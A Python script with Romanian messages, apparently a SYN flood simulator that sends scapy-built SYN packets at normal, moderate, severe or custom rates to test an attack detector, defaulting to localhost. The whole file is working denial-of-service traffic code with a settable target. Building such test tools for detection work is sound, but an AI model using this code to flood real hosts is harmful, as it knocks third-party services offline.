#!/usr/bin/env python3

from scapy.all import IP, TCP, send, RandShort
import time
import sys

class SYNFloodSimulator:
    
    def __init__(self, target_ip="127.0.0.1", target_port=80):
        self.target_ip = target_ip
        self.target_port = target_port
        
    def simulate_attack(self, rate, duration, attack_type="normal"):
        # simulare atac cu rata specificata
        type_labels = {
            "normal": "NORMAL - NU ar trebui detectat ca atac",
            "moderate": "SUSPECT - ar trebui detectat ca MODERATE",
            "severe": "MALICIOS - ar trebui detectat ca SEVERE"
        }
        
        print(f"\n[ATAC {attack_type.upper()}] {rate} SYN/secunda pentru {duration} secunde")
        print(f"Tip: Trafic {type_labels.get(attack_type, 'NECUNOSCUT')}\n")
        
        total_packets = rate * duration
        sent_count = 0
        start_time = time.time()
        
        # calculare interval intre pachete
        interval = 1.0 / rate if rate > 0 else 0.01
        
        try:
            while sent_count < total_packets:
                elapsed = time.time() - start_time
                if elapsed >= duration:
                    break
                
                # creare pachet SYN
                ip = IP(dst=self.target_ip)
                tcp = TCP(
                    sport=RandShort(),
                    dport=self.target_port,
                    flags="S"
                )
                
                send(ip/tcp, verbose=0)
                sent_count += 1
                
                # afisare progres
                if sent_count % (10 * max(rate, 1)) == 0:
                    print(f"  Trimise: {sent_count} pachete...")
                
                time.sleep(interval)
                
        except KeyboardInterrupt:
            print(f"\n[STOP] Atac oprit de utilizator dupa {sent_count} pachete")
            return sent_count
        except Exception as e:
            print(f"\n[ERROR] Eroare in timpul atacului: {e}")
            return sent_count
        
        print(f" Atac {attack_type} finalizat: {sent_count} pachete trimise\n")
        return sent_count
    
    def run_attack_sequence(self):
        # secventa completa de testare cu 3 faze
        print("\n" + "="*70)
        print("  SIMULATOR ATAC SYN FLOOD - MOD TESTARE")
        print("="*70)
        print(f"  Tinta: {self.target_ip}:{self.target_port}")
        print(f"  Mod: SIMULARE LOCALHOST (sigur)")
        print("="*70)
        
        print("\n[PHASE 1] Normal traffic (30s)...")
        self.simulate_attack(rate=5, duration=30, attack_type="normal")
        time.sleep(2)
        
        print("\n[PHASE 2] Moderate attack (60s)...")
        self.simulate_attack(rate=50, duration=60, attack_type="moderate")
        time.sleep(2)
        
        print("\n[PHASE 3] Severe attack (60s)...")
        self.simulate_attack(rate=150, duration=60, attack_type="severe")
        
        print("\n[ATTACKER] Attack sequence completed!")


def interactive_menu():
    # meniu pentru selectare tip atac
    print("\n" + "="*70)
    print("  SIMULATOR ATAC SYN FLOOD")
    print("="*70)
    print("\nAlege tipul de atac:\n")
    print("  1. Trafic NORMAL (5 SYN/s, 30s)")
    print("  2. Atac MODERAT (50 SYN/s, 60s)")
    print("  3. Atac SEVER (150 SYN/s, 60s)")
    print("  4. Secventa COMPLETA (toate fazele)")
    print("  5. Atac CUSTOM (parametri personalizati)")
    print("  0. Iesire")
    print("\n" + "="*70)
    
    try:
        choice = input("\nAlege optiune [0-5]: ").strip()
        return choice
    except KeyboardInterrupt:
        print("\n[EXIT] Simulare anulata")
        sys.exit(0)


if __name__ == "__main__":
    print("\n" + "="*70)
    print("  SIMULATOR ATACURI SYN FLOOD - WSL2 Edition")
    print("="*70)
    print("\n ATENTIE: Ruleaza doar pe localhost pentru testare!")
    print("Asigura-te ca detectorul ruleaza inainte de a porni atacul.\n")
    
    # verificare mod automat
    if len(sys.argv) > 1 and sys.argv[1] == "--auto":
        print("[AUTO MODE] Pornire secventa automata...\n")
        time.sleep(10)
        
        simulator = SYNFloodSimulator()
        simulator.run_attack_sequence()
        sys.exit(0)
    
    # mod interactiv
    simulator = SYNFloodSimulator()
    
    while True:
        choice = interactive_menu()
        
        if choice == "0":
            print("\n[EXIT] La revedere!")
            break
            
        elif choice == "1":
            print("\n[START] Trafic normal...")
            simulator.simulate_attack(rate=5, duration=30, attack_type="normal")
            
        elif choice == "2":
            print("\n[START] Atac moderat...")
            simulator.simulate_attack(rate=50, duration=60, attack_type="moderate")
            
        elif choice == "3":
            print("\n[START] Atac sever...")
            simulator.simulate_attack(rate=150, duration=60, attack_type="severe")
            
        elif choice == "4":
            print("\n[START] Secventa completa...")
            simulator.run_attack_sequence()
            break
            
        elif choice == "5":
            try:
                rate = int(input("Rata (pachete/secunda): "))
                duration = int(input("Durata (secunde): "))
                print(f"\n[START] Atac custom: {rate} pkt/s pentru {duration}s...")
                simulator.simulate_attack(rate=rate, duration=duration, attack_type="custom")
            except ValueError:
                print("[ERROR] Valori invalide!")
            except KeyboardInterrupt:
                print("\n[CANCEL] Anulat")
                break
        else:
            print("[ERROR] Optiune invalida!")
        
        if choice in ["1", "2", "3", "5"]:
            try:
                cont = input("\nMai vrei sa rulezi un atac? (y/n): ").strip().lower()
                if cont != 'y':
                    print("\n[EXIT] La revedere!")
                    break
            except KeyboardInterrupt:
                print("\n[EXIT] La revedere!")
                break